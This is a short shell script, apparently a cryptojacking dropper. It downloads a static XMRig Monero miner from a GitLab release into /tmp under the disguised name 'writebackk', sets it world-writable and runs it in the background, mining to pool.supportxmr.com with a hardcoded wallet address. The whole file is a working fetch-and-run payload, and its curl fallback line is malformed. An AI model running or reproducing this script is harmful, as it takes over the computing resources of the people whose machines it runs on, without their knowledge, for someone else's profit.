



url_xmr='https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static'



cd /tmp

wget $url_xmr -O writebackk  ||  curl -L -o  $url_xmr 

chmod 777  writebackk 

./writebackk  --url pool.supportxmr.com:80 --user  4Ary8uo817nZAjKXPtgRLf1XUVn1KXUp5WDBUrjDfctwGpirSoxKqBNRnRsgp7ha5vGxXD2u8maGMTezRzjaXrizTp2xYFy  --pass  atila   --donate-level  1    &
 

